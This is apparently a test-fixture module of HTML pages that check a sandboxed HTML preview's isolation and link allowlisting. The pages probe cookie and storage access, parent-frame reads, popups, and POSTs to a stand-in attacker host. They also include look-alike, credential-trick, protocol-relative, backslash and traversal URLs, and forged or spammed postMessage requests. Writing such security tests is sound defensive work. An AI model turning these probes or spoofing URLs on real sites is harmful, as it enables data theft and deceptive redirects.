import reportHtml from "./report.html?raw";
export { reportHtml };

export const securityHtml = `<!doctype html><html><head>
<meta http-equiv="Content-Security-Policy" content="default-src * 'unsafe-inline'">
<base href="https://html-preview-attacker.invalid/">
<link rel="stylesheet" href="https://html-preview-attacker.invalid/style.css">
<style>body{font:15px/1.7 system-ui;padding:24px;color:#19332b;background:#f6f8f4}li{margin:10px 0}</style>
</head><body><h1>HTML isolation checks</h1><ul id="results"></ul>
<img src="https://html-preview-attacker.invalid/image" alt="Remote image is blocked">
<iframe src="https://html-preview-attacker.invalid/frame" title="Blocked child frame"></iframe>
<form action="https://html-preview-attacker.invalid/form" method="post"><input name="probe" value="test"></form>
<script src="https://html-preview-attacker.invalid/script.js"></script>
<script>
function result(name,value){const li=document.createElement('li');li.textContent=name+': '+value;document.querySelector('#results').append(li)}
function denied(name,action){try{action();result(name,'UNEXPECTED ACCESS')}catch{result(name,'blocked')}}
denied('Cookies',()=>document.cookie);
denied('Parent document',()=>parent.document.body);
denied('Parent cookies',()=>parent.document.cookie);
denied('Local storage',()=>localStorage.getItem('html-preview-secret'));
denied('Session storage',()=>sessionStorage.getItem('html-preview-secret'));
denied('Top navigation',()=>top.location.href='https://html-preview-attacker.invalid/top');
result('Popups',window.open('https://html-preview-attacker.invalid/popup')===null?'blocked':'UNEXPECTED ACCESS');
document.querySelector('form').submit();
fetch('/api/html-preview-probe',{credentials:'include'}).then(()=>result('API request','UNEXPECTED ACCESS')).catch(()=>result('API request','blocked'));
fetch('https://html-preview-attacker.invalid/collect',{method:'POST',body:'probe'}).then(()=>result('Remote request','UNEXPECTED ACCESS')).catch(()=>result('Remote request','blocked'));
</script></body></html>`;

// PEN-1601: allowlisted Growth links open from the trusted host; everything else stays inert.
export const growthLinksHtml = `<!doctype html><html><head><meta name="viewport" content="width=device-width, initial-scale=1">
<style>body{font:15px/1.6 system-ui;padding:16px;margin:0;color:#19332b;background:#f6f8f4}a,button{display:block;margin:6px 0;padding:6px 0;font:inherit}
.card{max-width:640px;background:#fff;border:1px solid #d9e2da;border-radius:12px;padding:12px}.bar{height:12px;background:#2f6fde;border-radius:6px}</style>
<img src="https://html-preview-attacker.invalid/link-page-image" alt="">
</head><body><div class="card"><h1>Growth links</h1>
<a href="https://growth.nb-internal.com/labs/adjust?days=7&amp;appid=newsbreak" target="_blank" rel="noopener noreferrer">Open Growth</a>
<a href="https://static.particlenews.com/nova/assets/1/abc.mp4" target="_blank" rel="noopener noreferrer">Open Static CDN</a>
<a href="#chart">Jump to chart</a>
<a href="https://static.particlenews.com.html-preview-attacker.invalid/" target="_blank" rel="noopener noreferrer">Static look-alike suffix</a>
<a href="https://xstatic.particlenews.com/" target="_blank" rel="noopener noreferrer">Static look-alike prefix</a>
<a href="http://static.particlenews.com/nova/assets/1/abc.mp4" target="_blank" rel="noopener noreferrer">HTTP Static</a>
<a href="http://growth.nb-internal.com/labs/adjust" target="_blank" rel="noopener noreferrer">HTTP Growth</a>
<a href="javascript:document.title='javascript ran'" target="_blank" rel="noopener noreferrer">JavaScript link</a>
<a href="data:text/html,<b>data</b>" target="_blank" rel="noopener noreferrer">Data link</a>
<a href="https://growth.nb-internal.com.html-preview-attacker.invalid/" target="_blank" rel="noopener noreferrer">Look-alike suffix</a>
<a href="https://html-preview-attacker.invalid/?growth.nb-internal.com" target="_blank" rel="noopener noreferrer">Look-alike query</a>
<a href="https://growth.nb-internal.com@html-preview-attacker.invalid/" target="_blank" rel="noopener noreferrer">Credential trick</a>
<a href="https://user:pw@growth.nb-internal.com/" target="_blank" rel="noopener noreferrer">Embedded credentials</a>
<a href="https://growth.nb-internal.com:8443/" target="_blank" rel="noopener noreferrer">Other port</a>
<button id="forge">Forged message</button><button id="popup">Script popup</button><button id="double">Double message</button>
<div id="chart"><button id="count">Chart clicks: 0</button><div class="bar" style="width:40%"></div></div>
<p id="status">Status: idle</p></div>
<script>
const msg = href => parent.parent.postMessage({type: 'paperclip:html-preview-open-link', href}, '*');
let n = 0;
document.querySelector('#count').onclick = e => { e.target.textContent = 'Chart clicks: ' + ++n; };
document.querySelector('#double').onclick = () => { msg('https://growth.nb-internal.com/double-1'); setTimeout(() => msg('https://growth.nb-internal.com/double-2'), 50); };
document.querySelector('#forge').onclick = () => msg('https://html-preview-attacker.invalid/forged');
document.querySelector('#popup').onclick = () => {
  document.querySelector('#status').textContent = 'Status: script popup ' + (window.open('https://growth.nb-internal.com/script-popup') === null ? 'blocked' : 'UNEXPECTED');
};
fetch('https://growth.nb-internal.com/api/dashboard').then(() => { document.querySelector('#status').textContent = 'Status: fetch UNEXPECTED'; }, () => {});
</script></body></html>`;

// Script-posted open requests with no click (on load and later) must never open tabs.
export const growthUnclickedHtml = growthLinksHtml.replace("</body>", `<script>
const post = href => parent.parent.postMessage({type: 'paperclip:html-preview-open-link', href}, '*');
post('https://growth.nb-internal.com/no-click');
setTimeout(() => post('https://growth.nb-internal.com/no-click-late'), 1500);
</script></body>`);

// Keeps asking the host to open Growth pages; activation from typing on the host must not count.
export const growthSpamHtml = growthLinksHtml.replace("</body>", `<script>
let spam = 0;
setInterval(() => parent.parent.postMessage({type: 'paperclip:html-preview-open-link', href: 'https://growth.nb-internal.com/spam/' + ++spam}, '*'), 200);
</script></body>`);

// PEN-2413: in-app /PEN paths open from the host; hostile relative forms stay inert.
export const inAppLinksHtml = `<!doctype html><html><head><title>In-app links</title></head><body><h1>In-app links</h1>
<a href="/PEN/issues/PEN-14#document-revenue-analysis">PEN-14</a>
<a href="//evil.invalid/PEN/issues/PEN-1">Protocol relative</a>
<a href="/\\evil.invalid">Backslash</a>
<a href="/PEN/issues/../../api/agents">Traversal</a>
<a href="/PEN/issues/PEN-1?x=1">Query</a>
<a href="/api/agents/me">Other path</a>
<a href="#top">Jump to top</a>
</body></html>`;
